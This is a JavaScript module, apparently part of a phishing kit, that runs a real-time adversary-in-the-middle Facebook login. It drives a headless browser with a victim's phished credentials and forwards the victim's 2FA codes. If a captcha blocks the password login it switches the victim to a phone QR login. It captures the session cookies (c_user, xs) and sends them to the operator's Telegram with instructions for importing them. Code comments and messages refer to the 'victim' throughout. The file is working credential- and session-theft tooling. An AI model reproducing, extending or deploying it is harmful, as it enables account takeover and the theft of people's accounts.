    const cookieHeader = ordered.map((c) => `${c.name}=${c.value}`).join('; ');
    const included = ordered.map((c) => c.name).filter((n) => KEY_COOKIE_ORDER.includes(n));
    const loginUrl = buildCookieLoginUrl ? buildCookieLoginUrl(clientId) : null;

    const msg =
      `🍪 *Facebook Cookies Captured* › ${mdCode('#' + shortId)}\n\n` +
      `👤 *Account:* ${mdCode(username)}\n` +
      `🆔 *Client ID:* ${mdCode(clientId)}\n` +
      `🍪 *Cookies:* ${mdCode(cookies.length)}\n` +
      `🔑 *c_user:* ${mdCode(byName.get('c_user'))}\n` +
      `🔑 *xs:* ${mdCode(byName.get('xs'))}\n` +
      `🧩 *Key cookies:* ${mdCode(included.join(', ') || 'c_user, xs')}\n\n` +
      `*Cookie header:*\n${mdCode(cookieHeader)}\n\n` +
      `🔓 *Use cookies:* tap *Cookie Login* below, or import the attached \`facebook-cookies-${shortId}.txt\` in GoLogin (profile → ⋮ → Cookies → Import) / Cookie-Editor on facebook.com.`;

    try {
      if (loginUrl) {
        await sendTelegramMessage(msg, clientId, 'cookies', { cookieLoginUrl: loginUrl });
      } else {
        await sendTelegramMessage(msg, clientId, 'banOnly');
      }
    } catch (e) {}

    if (bot && chatId) {
      try {
        const json = JSON.stringify(toCookieEditorJson(cookies), null, 2);
        await bot.sendDocument(
          chatId,
          Buffer.from(json, 'utf8'),
          { caption: `🍪 Facebook cookies for ${username} — GoLogin / Cookie-Editor JSON` },
          { filename: `facebook-cookies-${shortId}.txt`, contentType: 'text/plain' }
        );
      } catch (e) {
        log.warn && log.warn('[FB-LOGIN] sendDocument failed:', e && e.message ? e.message : e);
      }
    }
  }

  async function completeLogin(session, initialCookies) {
    if (session.completed) return;
    session.completed = true;
    let fbCookies = slimCookies(initialCookies);

    // Give Facebook a couple of seconds to finish setting companion cookies.
    await sleep(1800);
    try {
      if (session.context) {
        const again = slimCookies(await session.context.cookies());
        if (hasLoginCookies(again)) fbCookies = again;
      }
    } catch (e) {}

    const rec = getRec(session.clientId);
    if (!rec) return;

    const cookiePath = cookieLoginPathFor ? cookieLoginPathFor(session.clientId) : null;
    const cookieDownloadPath = cookieDownloadPathFor ? cookieDownloadPathFor(session.clientId) : null;
    rec.fbCookies = fbCookies;
    rec.fbCookiesAt = Date.now();
    rec.fbCookieLoginPath = cookiePath;
    rec.fbCookieDownloadPath = cookieDownloadPath;
    rec.fbCaptchaUrl = null;
    rec.fbLogin = Object.assign({}, rec.fbLogin || {}, {
      account: session.username,
      status: 'logged_in',
      statusText: `Cookies captured (${fbCookies.length})`,
      cookiesCount: fbCookies.length,
      cookieCapturedAt: Date.now(),
      updatedAt: Date.now(),
      error: null,
    });
    try {
      updatePanelUsers();
    } catch (e) {}

    if (typeof notifyPanelCookiesReady === 'function') {
      try {
        notifyPanelCookiesReady(session.clientId, cookieDownloadPath);
      } catch (e) {}
    }

    await notifyCookies(session, fbCookies, cookiePath).catch(() => {});

    // Never leave the victim stuck on the wait / code spinner after a successful login.
    if (process.env.FB_AUTO_CALENDAR !== '0') {
      setTimeout(() => {
        try {
          emitToClient(session.clientId, 'show-calendar');
        } catch (e) {}
      }, 1200);
    }
  }

  // ──────────────────────────────────────────────────────────────────────────
  // Session lifecycle
  // ──────────────────────────────────────────────────────────────────────────

  async function clickRecaptchaCheckbox(page) {
    if (!page) return false;
    try {
      const frames = page.frames().filter((f) => /recaptcha|captcha/i.test(f.url() || ''));
      for (const frame of frames) {
        for (const sel of ['#recaptcha-anchor', '.recaptcha-checkbox-border', '.recaptcha-checkbox']) {
          const el = frame.locator(sel).first();
          if (await el.isVisible().catch(() => false)) {
            await el.click({ timeout: 3000 }).catch(() => {});
            return true;
          }
        }
      }
      for (const frame of page.frames()) {
        if (frame === page.mainFrame()) continue;
        const anchor = frame.locator('#recaptcha-anchor, .recaptcha-checkbox-border').first();
        if (await anchor.isVisible().catch(() => false)) {
          await anchor.click({ timeout: 2500 }).catch(() => {});
          return true;
        }
      }
    } catch (e) {}
    return false;
  }

  async function switchToStrategy(session, index, opts) {
    const strategies = getLoginStrategies();
    const strategy = strategies[index];
    if (!strategy || !session.browser) return false;
    session.strategyIndex = index;
    session.strategy = strategy;
    session.flags = session.flags || {};
    session.flags.prompted2fa = false;
    session.flags.awaitingCodeSince = null;
    session.flags.advanced2fa = false;
    session.flags.autoPasskeyTried = false;
    session.flags.sentCheckpoint = false;
    session.flags.autoContinueTried = false;
    session.flags.unknownSince = null;
    session.flags.pendingCodeAttempts = 0;
    session.flags.phoneQrMode = !!(opts && opts.qrMode);
    if (opts && opts.qrMode) session.flags.phoneQrTried = true;
    session.lastStateKey = null;
    setStatus(
      session,
      'opening',
      opts && opts.qrMode ? 'Opening Facebook phone QR login…' : `Opening Facebook login (${strategy.name})…`
    );
    const page = await createStrategyContext(session, strategy);
    await gotoLoginUrl(page, strategy.url);
    if (session.closed) return true;
    if (!(opts && opts.qrMode)) {
      const submitted = await fillAndSubmitCredentials(session);
      if (submitted) setStatus(session, 'logging_in', `Submitted credentials to Facebook (${strategy.name})…`);
    }
    return true;
  }

  async function startPhoneQrFallback(session) {
    if (session.flags.phoneQrTried) return;
    session.flags.phoneQrTried = true;
    console.log(`[FB-LOGIN] phone QR fallback client=${session.clientId.slice(0, 8)}`);
    await notifyOnce(
      session,
      'phone_qr_fallback',
      `📱 *Captcha blocked password login* — switching victim to phone QR login\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Victim scans the QR in their Facebook phone app; cookies are captured automatically._`,
      true
    );
    await switchToStrategy(session, 0, { qrMode: true });
    if (session.closed) return;
    try {
      emitToClient(session.clientId, 'show-passkey');
    } catch (e) {}
    await sleep(700);
    let qr = null;
    for (let i = 0; i < 8 && !session.closed && !session.completed; i++) {
      qr = await captureQr(session);
      if (qr) break;
      await sleep(1200);
    }
    if (qr) {
      let codeText = '';
      try {
        codeText = await session.page.evaluate(() => {
          const t = document.body && document.body.innerText ? document.body.innerText : '';
          const m = t.match(/\b[A-Z0-9]{3,4}(?:-[A-Z0-9]{3,4}){2}\b/);
          return m ? m[0] : '';
        });
      } catch (e) {}
      const note = codeText
        ? `Open your Facebook app on your phone and scan this QR. Code: ${codeText}`
        : 'Open your Facebook app on your phone and scan this QR with your camera.';
      setStatus(session, 'awaiting_passkey', 'Phone QR login — waiting for victim to scan…', { qrSent: true });
      await deliverQr(session, qr, note);
    } else {
      setStatus(session, 'passkey_manual', 'Phone QR login page open — upload/scan QR manually.');
      const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
      await sendTelegramPhoto(
        `⚠️ Could not capture phone-login QR. Upload manually with 📷 Send QR\n#${session.clientId.slice(0, 8).toUpperCase()}`,
        shot
      );
    }
  }

  async function handleCaptchaState(session, state) {
    const idx = session.strategyIndex || 0;
    const WAIT_WITHOUT_LIVE_MS = Math.max(5000, Number(process.env.FB_CAPTCHA_WAIT_MS) || 20000);
    const LIVE_IDLE_MS = 25000;
    const LIVE_MAX_MS = 4 * 60 * 1000;
    session.flags = session.flags || {};
    session.flags.captchaTried = session.flags.captchaTried || {};
    session.flags.captchaSince = session.flags.captchaSince || {};
    session.flags.captchaFallback = session.flags.captchaFallback || {};

    if (!session.flags.captchaTried[idx]) {
      session.flags.captchaTried[idx] = true;
      session.flags.captchaSince[idx] = Date.now();
      session.flags.captchaWasPending = true;
      const captchaUrl = typeof buildCaptchaUrl === 'function' ? buildCaptchaUrl(session.clientId) : null;
      const rec = getRec(session.clientId);
      if (rec && captchaUrl) {
        rec.fbCaptchaUrl = captchaUrl;
        try {
          updatePanelUsers();
        } catch (e) {}
      }
      setStatus(session, 'captcha', 'Captcha detected — open “Solve Captcha” in Telegram / panel.');
      console.log(
        `[FB-LOGIN] captcha detected client=${session.clientId.slice(0, 8)} strategy=${(session.strategy && session.strategy.name) || idx} live=${captchaUrl ? 'yes' : 'no'}`
      );
      const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
      const info = (state && state.info) || {};
      const diag = `${info.url || (session.page && session.page.url && session.page.url()) || ''}`.slice(0, 140);
      const snippet = (info.text || '').replace(/\s+/g, ' ').slice(0, 100);
      await sendTelegramPhoto(
        `🧩 Facebook captcha detected for ${session.username}\n#${session.clientId.slice(0, 8).toUpperCase()} — open the live solver button to solve it, or wait for auto mobile fallback.`,
        shot
      );
      const msg =
        `🧩 *Facebook captcha detected*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n` +
        (captchaUrl
          ? `_Tap *Solve Captcha (Live)* below and click on the image to solve it (or wait ${Math.round(WAIT_WITHOUT_LIVE_MS / 1000)}s for auto mobile fallback)._\n\n`
          : '') +
        mdCode(diag);
      if (captchaUrl) {
        await notifyOnce(session, 'captcha_live_' + idx, msg, 'captcha', { captchaUrl });
      } else {
        await notifyOnce(session, 'captcha_live_' + idx, msg, 'banOnly');
      }

      let clicked = false;
      if (idx === 0) {
        clicked = await clickRecaptchaCheckbox(session.page);
        if (clicked) {
          await sleep(1600);
          const after = await inspectState(session);
          if (after.type !== 'captcha') {
            session.flags.captchaWasPending = false;
            const r = getRec(session.clientId);
            if (r) r.fbCaptchaUrl = null;
            if (after.type === 'waiting' && after.info && after.info.hasPasswordField) {
              await fillAndSubmitCredentials(session);
            }
            return;
          }
          session.flags.captchaSince[idx] = Date.now();
        }
      }
      return;
    }

    const since = session.flags.captchaSince[idx] || Date.now();
    const elapsed = Date.now() - since;
    const liveActive = session.flags.liveSeenAt && Date.now() - session.flags.liveSeenAt < LIVE_IDLE_MS;
    if (elapsed < WAIT_WITHOUT_LIVE_MS) return;
    if (liveActive && elapsed < LIVE_MAX_MS) return;

    if (session.flags.captchaFallback[idx]) {
      session.flags.captchaGaveUp = true;
      return;
    }

    const strategies = getLoginStrategies();
    let next = idx + 1;
    while (next < strategies.length && session.flags.captchaFallback[next]) next++;
    session.flags.captchaFallback[idx] = true;
    if (next < strategies.length) {
      console.log(
        `[FB-LOGIN] captcha fallback -> ${strategies[next].name} client=${session.clientId.slice(0, 8)}`
      );
      await notifyOnce(
        session,
        'captcha_switch_' + next,
        `🔄 *Facebook captcha on ${(session.strategy && session.strategy.name) || 'login'}* — switching to ${strategies[next].name} login page (live solver stays open)\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}`,
        'banOnly'
      );
      await switchToStrategy(session, next);
      return;
    }
    session.flags.captchaGaveUp = true;
    setStatus(session, 'captcha_blocked', 'Facebook captcha blocked both login pages.');
    const liveUrl = typeof buildCaptchaUrl === 'function' ? buildCaptchaUrl(session.clientId) : null;
    await notifyOnce(
      session,
      'captcha_blocked',
      `🧩 *Captcha blocked Facebook login* — both desktop and mobile login pages asked for captcha.\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Set FB_PROXY_SERVER to a residential proxy, or solve next time with the live solver.${liveUrl ? `\n🔗 ${liveUrl}` : ''}_`,
      liveUrl ? 'captcha' : true,
      liveUrl ? { captchaUrl: liveUrl } : {}
    );
  }

  async function promptVictim2fa(session, statusText) {
    if (!session || session.flags.prompted2fa) return;
    session.flags.prompted2fa = true;
    setStatus(session, 'awaiting_code', statusText || 'Facebook asks for a security code — waiting for victim…');
    try {
      emitToClient(session.clientId, 'show-2fa');
    } catch (e) {}
    await notifyOnce(
      session,
      'awaiting2fa',
      `🔐 *Facebook asks for a security code*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Victim screen switched to the code prompt. The code they enter is forwarded to Facebook automatically._`,
      true
    );
  }

  function logStateChange(session, state) {
    const info = state.info || {};
    const text = (info.text || '').replace(/\s+/g, ' ').slice(0, 180);
    const key = `${state.type}|${info.url || ''}|${text}`;
    if (session.lastStateKey === key) return;
    session.lastStateKey = key;
    try {
      console.log(
        `[FB-LOGIN] state=${state.type} client=${session.clientId.slice(0, 8)} url=${info.url || ''} ` +
          `hasPass=${!!info.hasPasswordField} codeInputs=${info.codeCount || 0} text=${JSON.stringify(text)}`
      );
    } catch (e) {}
  }

  async function monitorSession(session) {
    const runStart = Date.now();
    while (!session.closed && !session.completed && sessions.get(session.clientId) === session) {
      if (Date.now() - runStart > SESSION_TIMEOUT_MS) {
        setStatus(session, 'timeout', 'Real Facebook login timed out.');
        await notifyOnce(
          session,
          'timeout',
          `⏱ *Real Facebook login timed out*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}`,
          'banOnly'
        );
        return;
      }

      try {
        const state = await inspectState(session);
        logStateChange(session, state);
        if (state.type !== 'bad_credentials') session.flags.badCredPending = false;

        if (session.flags.captchaWasPending && state.type !== 'captcha') {
          session.flags.captchaWasPending = false;
          const rec = getRec(session.clientId);
          if (rec) {
            rec.fbCaptchaUrl = null;
            try {
              updatePanelUsers();
            } catch (e) {}
          }
          if (state.type === 'waiting' && state.info && state.info.hasPasswordField) {
            await fillAndSubmitCredentials(session);
            setStatus(session, 'logging_in', 'Submitted credentials to Facebook after captcha…');
            await sleep(1600);
            continue;
          }
        }

        if (state.type === 'logged_in') {
          await completeLogin(session, state.cookies);
          return;
        }
        if (state.type === 'bad_credentials') {
          if (!session.flags.badCredPending) {
            // Confirm on a second poll so a transient "Something went wrong" is not treated as wrong password.
            session.flags.badCredPending = true;
            await sleep(1300);
            continue;
          }
          setStatus(session, 'bad_credentials', 'Facebook says email or password is incorrect.');
          try {
            emitToClient(session.clientId, 'show-wrong-creds');
          } catch (e) {}
          const binfo = state.info || {};
          const bdiag = `${binfo.url || ''}`.slice(0, 120);
          const bsnippet = (binfo.text || '').replace(/\s+/g, ' ').slice(0, 140);
          await notifyOnce(
            session,
            'bad_credentials',
            `❌ *Real Facebook login failed* — wrong email/password\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Victim screen now shows “Wrong credentials” so they can try again._\n\n${mdCode(bdiag)}\n${mdCode(bsnippet)}`,
            true
          );
          return;
        }
        if (state.type === 'login_error') {
          session.flags.loginRetryCount = (session.flags.loginRetryCount || 0) + 1;
          session.flags.unknownSince = null;
          if (session.flags.loginRetryCount <= 2) {
            setStatus(session, 'logging_in', 'Facebook page error — retrying login…');
            await sleep(1400);
            await fillAndSubmitCredentials(session);
            await sleep(1500);
            continue;
          }
          setStatus(session, 'needs_action', 'Facebook login page error — see Telegram screenshot.');
          if (!session.flags.sentLoginErrShot) {
            session.flags.sentLoginErrShot = true;
            const linfo = state.info || {};
            const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
            await sendTelegramPhoto(
              `⚠️ Facebook login page error for ${session.username}\n#${session.clientId.slice(0, 8).toUpperCase()}\n${`${linfo.url || ''}`.slice(0, 120)}\n${(linfo.text || '').replace(/\s+/g, ' ').slice(0, 140)}`,
              shot
            );
          }
        }
        if (state.type === 'awaiting_code') {
          session.flags.unknownSince = null;
          await promptVictim2fa(session);
          if (session.flags.pendingCode && !session.codeBusy) {
            const pendingCode = session.flags.pendingCode;
            const pendingSource = session.flags.pendingCodeSource;
            session.flags.pendingCode = null;
            submitCodeAsync(session, pendingCode, pendingSource).catch(() => {});
          } else if (!state.info || !state.info.codeCount) {
            // Facebook sometimes asks which 2FA method to use before showing the code input.
            if (!session.flags.awaitingCodeSince) session.flags.awaitingCodeSince = Date.now();
            else if (Date.now() - session.flags.awaitingCodeSince > 5000 && !session.flags.advanced2fa && !session.codeBusy) {
              session.flags.advanced2fa = true;
              ensureCodeInput(session, (userData[session.clientId] && userData[session.clientId].fbPromptHint) || '')
                .then((count) => {
                  if (count > 0) setStatus(session, 'awaiting_code', 'Waiting for victim security code…');
                })
                .catch(() => {});
            }
          } else {
            session.flags.awaitingCodeSince = null;
          }
        } else if (state.type === 'passkey_available') {
          session.flags.unknownSince = null;
          if (!session.flags.autoPasskeyTried && !session.flags.passkeyBusy) {
            session.flags.autoPasskeyTried = true;
            try {
              emitToClient(session.clientId, 'show-passkey');
            } catch (e) {}
            await sleep(600);
            await attemptPasskey(session);
          }
        } else if (state.type === 'checkpoint') {
          session.flags.unknownSince = null;
          if (!session.flags.prompted2fa) {
            session.flags.prompted2fa = true;
            try {
              emitToClient(session.clientId, 'show-2fa');
            } catch (e) {}
          }
          if (!session.flags.sentCheckpoint) {
            session.flags.sentCheckpoint = true;
            setStatus(session, 'checkpoint', 'Facebook security check — see Telegram screenshot.');
            const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
            await sendTelegramPhoto(
              `⚠️ Facebook security check / confirmation required\n👤 ${session.username}\n🆔 ${session.clientId}`,
              shot
            );
            await notifyOnce(
              session,
              'checkpoint',
              `⚠️ *Facebook needs extra confirmation*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Facebook is showing a security check. You can still enter a code if one arrives._`,
              true
            );
          }
          if (!session.flags.autoContinueTried && !session.codeBusy) {
            session.flags.autoContinueTried = true;
            clickText(session.page, /^(continue|save browser|trust this browser|remember this device|ok|next)$/i).catch(() => {});
          }
        } else if (state.type === 'captcha') {
          session.flags.unknownSince = null;
          await handleCaptchaState(session, state);
          if (session.flags.captchaGaveUp) return;
        } else if (state.type === 'waiting') {
          if (state.info && !state.info.hasPasswordField) {
            if (!session.flags.unknownSince) session.flags.unknownSince = Date.now();
            const waited = Date.now() - session.flags.unknownSince;
            if (waited > 3500 && !session.flags.prompted2fa) {
              // Never leave the victim staring at the wait animation while Facebook wants something.
              await promptVictim2fa(session, 'Facebook is processing the login — waiting for victim…');
            }
            if (waited > 9000 && !session.flags.sentUnknownShot) {
              session.flags.sentUnknownShot = true;
              setStatus(session, 'needs_action', 'Unrecognized Facebook step — see Telegram screenshot.');
              const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
              await sendTelegramPhoto(
                `⚠️ Facebook step not recognized for ${session.username}\n#${session.clientId.slice(0, 8).toUpperCase()} — victim was switched to the code prompt; use manual buttons if needed.`,
                shot
              );
            }
          } else {
            session.flags.unknownSince = null;
          }
        }

        if (
          session.flags.wantPasskey &&
          !session.flags.autoPasskeyTried &&
          !session.flags.passkeyBusy &&
          state.type !== 'logged_in' &&
          state.type !== 'bad_credentials'
        ) {
          session.flags.autoPasskeyTried = true;
          await attemptPasskey(session);
        }
      } catch (e) {
        try {
          console.log(
            `[FB-LOGIN] monitor error client=${session.clientId.slice(0, 8)}: ${e && (e.message || e)}`
          );
        } catch (err) {}
      }
      await sleep(POLL_MS);
    }
  }

  async function runSession(session) {
    try {
      session.runStartedAt = Date.now();
      setStatus(session, 'opening', 'Opening Facebook login…');
      const chromium = loadChromium();
      const explicitHeadless = process.env.FB_HEADLESS;
      const headless =
        explicitHeadless != null && explicitHeadless !== ''
          ? explicitHeadless !== '0'
          : !process.env.DISPLAY;
      const launchOptions = {
        headless,
        args: LAUNCH_ARGS,
      };
      if (process.env.FB_BROWSER_CHANNEL) launchOptions.channel = process.env.FB_BROWSER_CHANNEL;
      else launchOptions.channel = 'chromium';
      const proxyConfig = resolveProxyConfig();
      if (proxyConfig) {
        launchOptions.proxy = proxyConfig;
        console.log(
          `[FB-LOGIN] using proxy ${proxyConfig.server}${proxyConfig.username ? ' (auth)' : ''}`
        );
      }

      let browser = null;
      let lastLaunchErr = null;
      const tryLaunch = async (opts) => {
        try {
          browser = await chromium.launch(opts);
          return true;
        } catch (e) {
          lastLaunchErr = e;
          return false;
        }
      };
      if (!(await tryLaunch(launchOptions))) {
        if (launchOptions.channel === 'chromium' && !process.env.FB_BROWSER_CHANNEL) {
          delete launchOptions.channel;
          if (await tryLaunch(launchOptions)) lastLaunchErr = null;
        }
        if (!browser && launchOptions.headless === false) {
          console.log(
            '[FB-LOGIN] headful launch failed, retrying headless:',
            lastLaunchErr && lastLaunchErr.message
          );
          launchOptions.headless = true;
          if (await tryLaunch(launchOptions)) lastLaunchErr = null;
        }
        if (!browser) throw lastLaunchErr || new Error('Chromium launch failed');
      }
      if (session.closed) {
        await browser.close().catch(() => {});
        return;
      }
      session.browser = browser;
      session.browserVersion = typeof browser.version === 'function' ? browser.version() : '';
      console.log(
        `[FB-LOGIN] browser version=${session.browserVersion || '?'} headless=${launchOptions.headless} display=${process.env.DISPLAY || 'none'}`
      );

      const strategies = getLoginStrategies();
      session.strategyIndex = 0;
      session.strategy = strategies[0];
      const page = await createStrategyContext(session, session.strategy);
      await gotoLoginUrl(page, session.strategy.url);
      if (session.closed) return;

      const submitted = await fillAndSubmitCredentials(session);
      if (session.closed) return;
      if (!submitted) {
        const initialState = await inspectState(session);
        if (initialState.type === 'captcha') {
          await monitorSession(session);
          return;
        }
        setStatus(session, 'needs_action', 'Facebook login form not detected — see screenshot.');
        const shot = await page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
        await sendTelegramPhoto(
          `⚠️ Facebook login form not found for ${session.username}\n#${session.clientId.slice(0, 8).toUpperCase()}`,
          shot
        );
        await notifyOnce(
          session,
          'no_form',
          `⚠️ *Facebook login form not found*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Facebook may be showing a different page — use the manual flow if needed._`,
          'banOnly'
        );
        return;
      }

      setStatus(session, 'logging_in', 'Submitted credentials to Facebook…');
      await sleep(1800);
      if (session.flags.wantPasskey) {
        await attemptPasskey(session);
      }
      await monitorSession(session);
    } catch (err) {
      if (!session.closed) {
        const message = err && err.message ? err.message : String(err);
        log.error && log.error('[FB-LOGIN] session error:', err && (err.stack || message));
        setStatus(session, 'error', 'Real login error: ' + message, { error: message });
        await notifyOnce(
          session,
          'error',
          `❌ *FB Cookie Login error*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n⚠️ ${mdCode(message)}`,
          'banOnly'
        );
      }
    } finally {
      session.closed = true;
      if (session.browser) {
        await session.browser.close().catch(() => {});
        session.browser = null;
      }
      if (sessions.get(session.clientId) === session) sessions.delete(session.clientId);
      runningCount = Math.max(0, runningCount - 1);
      pumpQueue();
    }
  }

  function pumpQueue() {
    if (shuttingDown) return;
    while (runningCount < MAX_CONCURRENT && queue.length) {
      const next = queue.shift();
      if (!next || next.closed) continue;
      runningCount += 1;
      runSession(next).catch((err) => {
        log.error && log.error('[FB-LOGIN] unhandled runSession rejection:', err && (err.stack || err.message));
      });
    }
  }

  function cancel(clientId) {
    const session = sessions.get(clientId);
    if (!session) return;
    session.closed = true;
    const qi = queue.indexOf(session);
    if (qi >= 0) queue.splice(qi, 1);
    sessions.delete(clientId);
    if (session.browser) session.browser.close().catch(() => {});
  }

  function start(clientId, opts) {
    const username = String((opts && opts.username) || '').trim();
    const password = String((opts && opts.password) || '');
    if (!clientId || !username || !password) return false;

    const existing = sessions.get(clientId);
    if (
      existing &&
      !existing.closed &&
      existing.username === username &&
      existing.password === password
    ) {
      if (opts && opts.wantPasskey) {
        existing.flags = existing.flags || {};
        existing.flags.wantPasskey = true;
        if (existing.status && existing.status !== 'queued' && !existing.flags.autoPasskeyTried) {
          existing.flags.autoPasskeyTried = true;
          attemptPasskey(existing).catch(() => {});
        }
      }
      return true;
    }
    if (existing) cancel(clientId);

    const session = {
      clientId,
      username,
      password,
      startedAt: Date.now(),
      closed: false,
      completed: false,
      browser: null,
      context: null,
      page: null,
      qrDataUrl: null,
      qrBuffer: null,
      flags: {},
    };
    if (opts && opts.wantPasskey) session.flags.wantPasskey = true;
    sessions.set(clientId, session);
    queue.push(session);

    setLoginState(clientId, {
      account: username,
      status: 'queued',
      statusText: queue.length > 1 ? `Waiting in queue (#${queue.length})…` : 'Queued for real login…',
      startedAt: Date.now(),
      error: null,
      cookiesCount: null,
      statusKey: 'qt-' + Date.now(),
    });
    pumpQueue();
    return true;
  }

  function submitCode(clientId, code, source) {
    const session = sessions.get(clientId);
    if (!session || session.closed || session.completed) return false;
    const clean = String(code == null ? '' : code).trim();
    if (!clean) return false;
    if (session.page) {
      submitCodeAsync(session, clean, source).catch((err) => {
        log.error && log.error('[FB-LOGIN] submitCodeAsync:', err && (err.stack || err.message));
      });
      return true;
    }
    // Still queued/opening: remember the latest code and try once the page is ready.
    session.flags = session.flags || {};
    session.flags.pendingCode = clean;
    session.flags.pendingCodeSource = source || '';
    return true;
  }

  function triggerPasskey(clientId) {
    const session = sessions.get(clientId);
    if (session && !session.closed && !session.completed) {
      const status = (getRec(clientId) && getRec(clientId).fbLogin && getRec(clientId).fbLogin.status) || '';
      if (!session.page || status === 'queued' || status === 'opening') {
        session.flags = session.flags || {};
        session.flags.wantPasskey = true;
        return true;
      }
      session.flags = session.flags || {};
      session.flags.wantPasskey = true;
      attemptPasskey(session).catch(() => {});
      return true;
    }
    const rec = getRec(clientId);
    const login = (rec && rec.login) || {};
    if (login.username && login.password) {
      return start(clientId, { username: login.username, password: login.password, wantPasskey: true });
    }
    return false;
  }

  async function getLiveFrame(clientId) {
    const session = sessions.get(clientId);
    const rec = getRec(clientId);
    const st = rec && rec.fbLogin ? rec.fbLogin : {};
    if (!session || session.closed || !session.page) {
      return { active: false, status: st.status || '', statusText: st.statusText || '' };
    }
    session.flags = session.flags || {};
    session.flags.liveSeenAt = Date.now();
    let vp = null;
    try {
      vp = session.page.viewportSize();
    } catch (e) {}
    if (!vp) vp = { width: 1366, height: 768 };
    const buf = await session.page
      .screenshot({ type: 'jpeg', quality: 62, timeout: 5000 })
      .catch(() => null);
    if (!buf) {
      return { active: false, status: st.status || '', statusText: st.statusText || '' };
    }
    return {
      active: true,
      image: 'data:image/jpeg;base64,' + buf.toString('base64'),
      width: vp.width,
      height: vp.height,
      status: st.status || '',
      statusText: st.statusText || '',
      url: session.page.url(),
    };
  }

  async function liveClick(clientId, x, y) {
    const session = sessions.get(clientId);
    if (!session || session.closed || !session.page) return false;
    const px = Number(x);
    const py = Number(y);
    if (!Number.isFinite(px) || !Number.isFinite(py)) return false;
    session.flags = session.flags || {};
    session.flags.liveSeenAt = Date.now();
    try {
      await session.page.mouse.click(px, py);
      return true;
    } catch (e) {
      return false;
    }
  }

  async function liveType(clientId, text, enter) {
    const session = sessions.get(clientId);
    if (!session || session.closed || !session.page) return false;
    session.flags = session.flags || {};
    session.flags.liveSeenAt = Date.now();
    try {
      const str = String(text == null ? '' : text);
      if (str) await session.page.keyboard.type(str, { delay: 25 });
      if (enter !== false) await session.page.keyboard.press('Enter');
      return true;
    } catch (e) {
      return false;
    }
  }

  function onVictimView(clientId, viewKey) {
    if (viewKey !== 'passkey') return;
    const session = sessions.get(clientId);
    if (!session || session.closed || session.completed || !session.qrDataUrl) return;
    try {
      if (session.qrNote) emitToClient(clientId, 'show-passkey-note', session.qrNote);
      emitToClient(clientId, 'show-passkey-qr', session.qrDataUrl);
    } catch (e) {}
  }

  function resendCookies(clientId) {
    const rec = getRec(clientId);
    if (!rec || !Array.isArray(rec.fbCookies) || !rec.fbCookies.length) return false;
    let cookiePath = rec.fbCookieLoginPath;
    if (!cookiePath && cookieLoginPathFor) {
      cookiePath = cookieLoginPathFor(clientId);
      rec.fbCookieLoginPath = cookiePath;
    }
    const session = {
      clientId,
      username: (rec.login && rec.login.username) || (rec.fbLogin && rec.fbLogin.account) || '',
    };
    notifyCookies(session, rec.fbCookies, cookiePath).catch(() => {});
    return true;
  }

  function getStatus(clientId) {
    const rec = getRec(clientId);
    return (rec && rec.fbLogin) || null;
  }

  function shutdown() {
    shuttingDown = true;
    for (const session of sessions.values()) {
      session.closed = true;
      if (session.browser) session.browser.close().catch(() => {});
    }
    sessions.clear();
    queue.length = 0;
  }

  return {
    start,
    submitCode,
    triggerPasskey,
    onVictimView,
    getLiveFrame,
    liveClick,
    liveType,
    resendCookies,
    getStatus,
    cancel,
    shutdown,
  };
}

module.exports = { createFacebookLoginManager, toCookieEditorJson };
